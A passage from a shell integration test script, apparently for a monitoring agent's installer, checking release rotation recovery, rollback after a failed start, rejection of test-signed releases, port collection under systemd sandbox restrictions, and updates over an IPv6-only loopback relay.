sh "$KEEP/.new/install-custom.sh" --exposure on >"$W/out" 2>&1 || fail "rotation recovery"
[ -f "$KEEP/current/$NAME-$ARCH.manifest" ] && [ -f "$KEEP/previous/$NAME-$ARCH.manifest" ] && [ ! -e "$KEEP/.new" ] && [ ! -e "$KEEP/.prev" ] ||
	fail "rotation not completed"
pass "an interrupted rotation of the kept releases is completed"

# ==== 14. a release that does not start is rolled back ====
if [ "$INIT" = systemd ]; then
	BAD=$(sha256sum "$W/good2/$NAME-$ARCH-unknown-linux-musl" | cut -d' ' -f1)
	# An explicitly authorised downgrade, so that the next update is a real one.
	expect 3 "back to $V1" sh "$W/good1/install-custom.sh" --allow-downgrade
	version_is "$V1 $EDITION"
	mkdir -p /etc/systemd/system/monitor-agent.service.d
	printf '#!/bin/sh\n[ "$(sha256sum /opt/monitor/monitor-agent | cut -c1-64)" != %s ]\n' "$BAD" >/usr/local/sbin/monitor-test-fail
	chmod 0755 /usr/local/sbin/monitor-test-fail
	printf '[Service]\nExecStartPre=/usr/local/sbin/monitor-test-fail\n' >/etc/systemd/system/monitor-agent.service.d/test-fail.conf
	systemctl daemon-reload
	systemctl restart monitor-agent
	relay good2
	before=$(state)
	expect 1 "a release whose service does not start" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
	grep -q 'did not start' "$W/out" || fail "no failed-start message"
	version_is "$V1 $EDITION"
	running || fail "previous agent not running"
	[ "$(state)" = "$before" ] || fail "the previous state was not restored"
	rm -rf /etc/systemd/system/monitor-agent.service.d
	systemctl daemon-reload
	systemctl restart monitor-agent
	expect 3 "the same release once it starts" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
	version_is "$V2 $EDITION"
	pass "a service that fails to start after the swap is rolled back to the previous binary and restarted"
fi

# ==== 15. the production build accepts nothing signed by a test key ====
if "$W/prod" verify-release "$W/good2/$NAME-$ARCH.manifest" >"$W/out" 2>&1; then fail "production build accepted a test release"; fi
pass "production build refuses a test-key release -- $(tail -n 1 "$W/out")"

# ==== 16. collection under the service's own restrictions ====
python3 -c '
import socket, time
s = []
def tcp(fam, addr, v6only=False):
    x = socket.socket(fam, socket.SOCK_STREAM); x.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    if v6only: x.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
    x.bind(addr); x.listen(); s.append(x)
def udp(fam, addr):
    x = socket.socket(fam, socket.SOCK_DGRAM); x.bind(addr); s.append(x)
tcp(socket.AF_INET, ("0.0.0.0", 7001)); tcp(socket.AF_INET6, ("::", 7002), True)
tcp(socket.AF_INET, ("127.0.0.1", 7003)); udp(socket.AF_INET, ("0.0.0.0", 7004)); udp(socket.AF_INET6, ("::1", 7005))
time.sleep(90)
' &
LISTENERS=$!
sleep 1
# The unit's sandbox through a transient unit where systemd can start one (not
# inside a Docker container); there, as on OpenRC, as the service user.
if [ "$INIT" = systemd ] && systemd-run --quiet --wait --pipe --collect true >/dev/null 2>&1; then
	sandbox() {
		systemd-run --quiet --wait --pipe --collect -p User=monitor-agent -p NoNewPrivileges=yes -p RestrictSUIDSGID=yes \
			-p ProtectSystem=strict -p ProtectHome=yes -p PrivateTmp=yes -p PrivateDevices=yes \
			-p "RestrictAddressFamilies=AF_INET AF_INET6 AF_NETLINK AF_UNIX" -p MemoryMax=64M "$@" "$BIN" exposure-check
	}
	sandbox >"$W/exposure.json" 2>"$W/exposure.err"
	sandbox -p ProcSubset=pid >"$W/hidden.json" 2>/dev/null
	if grep -q '"status":"unsupported"' "$W/hidden.json"; then
		pass "a sandbox hiding /proc/net reads as unsupported, not as no ports"
	elif systemd-detect-virt -c -q 2>/dev/null; then
		# An unprivileged container (LXC) cannot mount a pid-only /proc, so
		# systemd leaves ProcSubset unapplied there; nothing is hidden to test.
		echo "SKIP  ProcSubset=pid is not enforced in this container ($(systemd-detect-virt -c))"
	else
		fail "ProcSubset=pid did not read as unsupported: $(cat "$W/hidden.json")"
	fi
else
	su -s /bin/sh monitor-agent -c "$BIN exposure-check" >"$W/exposure.json" 2>"$W/exposure.err"
fi
kill "$LISTENERS" 2>/dev/null || true
cat "$W/exposure.err"
grep -q '"status":"ok"' "$W/exposure.json" || fail "collection as monitor-agent: $(cat "$W/exposure.json")"
for want in '"t","0.0.0.0",7001' '"t","::",7002' '"t","127.0.0.1",7003' '"u","0.0.0.0",7004' '"u","::1",7005'; do
	grep -qF "[$want" "$W/exposure.json" || fail "collection as monitor-agent missed $want"
done
for absent in '"pid"' '"user"' '"uid"' '"comm"' '"cmdline"'; do
	grep -qF "$absent" "$W/exposure.json" && fail "collection names $absent"
done
pass "collection as monitor-agent under the service restrictions saw all five root-owned test endpoints, and no process or user"

# ==== 17. IPv6 only: the relay over [::1], GitHub unreachable ====
if command -v unshare >/dev/null 2>&1 && command -v ip >/dev/null 2>&1 && unshare -n true 2>/dev/null; then
	# A network namespace with loopback only, and no IPv4 even there.
	cat >"$W/v6.sh" <<EOF
ip link set lo up
ip addr del 127.0.0.1/8 dev lo 2>/dev/null || true
if curl -fsS --max-time 5 -o /dev/null https://github.com 2>/dev/null; then echo "github reachable"; exit 9; fi
sh "$KEEP/current/install-custom.sh" --upgrade --from github --version "$V2" --dry-run && exit 8
exit 0
EOF
	rc=0
	before=$(state)
	unshare -n sh "$W/v6.sh" >"$W/out" 2>&1 || rc=$?
	[ "$rc" = 0 ] && [ "$(state)" = "$before" ] || { cat "$W/out"; fail "IPv6-only namespace run: exit $rc"; }
	grep -q 'could not download' "$W/out" || { cat "$W/out"; fail "the GitHub source did not fail cleanly without IPv4"; }
	pass "IPv6-only namespace: the GitHub source fails cleanly and nothing changes"
	before=$(state)
	python3 -c 'import http.server, socketserver, functools, sys, socket
class S(socketserver.ThreadingMixIn, http.server.HTTPServer): address_family = socket.AF_INET6
h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=sys.argv[1])
S(("::1", int(sys.argv[2])), h).serve_forever()' "$W/www" $((PORT + 2)) >/dev/null 2>&1 &
	V6=$!
	sleep 1
	expect 0 "relay over IPv6" sh "$KEEP/current/install-custom.sh" --upgrade --from "http://[::1]:$((PORT + 2))/agent/custom" --version "$V2"
	kill "$V6" 2>/dev/null || true
	[ "$(state)" = "$before" ] || fail "changed"
	pass "the relay reached over IPv6 ([::1]) serves and verifies a release"
else
	echo "SKIP  IPv6-only namespace (unshare not permitted here)"
fi

# ==== 18. back to the official agent ====
sh "$W/install.sh" --upgrade --binary "$W/official" >"$W/out" 2>&1 || fail "back to official"
official_is_installed
running || fail "official agent not running"
pass "switched back to the official agent with install.sh"
echo "ALL $STEPS PASSED ($INIT, $ARCH)"
